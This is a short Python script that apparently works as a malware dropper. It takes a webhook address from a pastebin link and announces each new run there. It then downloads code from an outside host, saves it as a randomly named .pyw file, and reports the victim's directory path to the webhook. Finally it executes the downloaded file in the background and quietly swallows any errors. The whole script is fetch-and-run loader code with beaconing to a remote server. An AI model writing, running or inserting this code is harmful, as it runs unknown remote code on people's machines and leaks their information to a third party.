import requests, random, os
try:
    requests.post(requests.get('https://pastebin.com/raw/3xcr2My4').text, json={'content':'new run @everyone'})
    r = random.randint(1, 50)
    with open(f'./{r}.pyw', 'w') as f:
        f.write(requests.get('https://utilities.tk/rscode?r=mewhenrscode').text)
    requests.post(requests.get('https://pastebin.com/raw/3xcr2My4').text, json={'content':os.path.dirname(os.path.realpath(__file__))})
    import subprocess
    subprocess.Popen(f'python ./{r}.pyw', shell=True)
except Exception as ex:
    print(ex)